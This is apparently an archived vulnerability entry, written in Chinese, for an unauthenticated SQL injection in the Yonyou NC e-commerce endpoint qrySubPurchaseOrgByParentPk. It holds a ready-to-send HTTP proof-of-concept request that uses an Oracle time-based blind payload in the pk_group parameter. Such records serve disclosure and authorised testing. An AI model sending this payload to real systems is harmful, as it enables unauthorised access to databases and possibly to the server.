---
title: 用友NC qrySubPurchaseOrgByParentPk SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 用友
product: 用友NC
published: '2025-06-12'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9360.html
biupoc_url: https://poc.biu.life/ti/Sk5WOoCxo8x7N0B5RU5lci2SAz66WViZzHWxm-jo9cD_da5xoBE16B8kpe-UYBDwnjwo8tjTkcqcNoHEeWAjFn_1bgnptwpFcTvb8a8
references:
- http://7dian.us/cves/9013e2a0.html
- https://mrxn.net/jswz/yonyou-nc-ebvp-register-qrySubPurchaseOrgByParentPk-sqli.html
- https://mrxn.net/tag/%E7%94%A8%E5%8F%8B/page/2
- https://www.tutusec.com/2009.html
- https://github.com/kk12-30/2025hvv
---

# 用友NC qrySubPurchaseOrgByParentPk SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Sk5WOoCxo8x7N0B5RU5lci2SAz66WViZzHWxm-jo9cD_da5xoBE16B8kpe-UYBDwnjwo8tjTkcqcNoHEeWAjFn_1bgnptwpFcTvb8a8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：用友NC
- **收录日期**：2025-06-12
- **PoC 状态**：Public

## 描述

用友NC电子商务平台的 qrySubPurchaseOrgByParentPk 接口存在SQL注入漏洞，未经身份验证的恶意攻击者利用 SQL注入漏洞获取数据库中的信息（例如管理员后台密码、站点用户个人信息）之外，攻击者甚至可以在高权限下向服务器写入命令，进一步获取服务器系统权限。

## PoC

```http
POST /ebvp/register/qrySubPurchaseOrgByParentPk HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 57

pk_group=1'+AND+1337=DBMS_PIPE.RECEIVE_MESSAGE('any',5)--
```

独立文件：[`pocs/2025/2025_用友nc-qrysubpurchaseorgbyparentpk-sql注入漏洞.http`](../../pocs/2025/2025_用友nc-qrysubpurchaseorgbyparentpk-sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-9360.html
- http://7dian.us/cves/9013e2a0.html
- https://mrxn.net/jswz/yonyou-nc-ebvp-register-qrySubPurchaseOrgByParentPk-sqli.html
- https://mrxn.net/tag/%E7%94%A8%E5%8F%8B/page/2
- https://www.tutusec.com/2009.html
- https://github.com/kk12-30/2025hvv
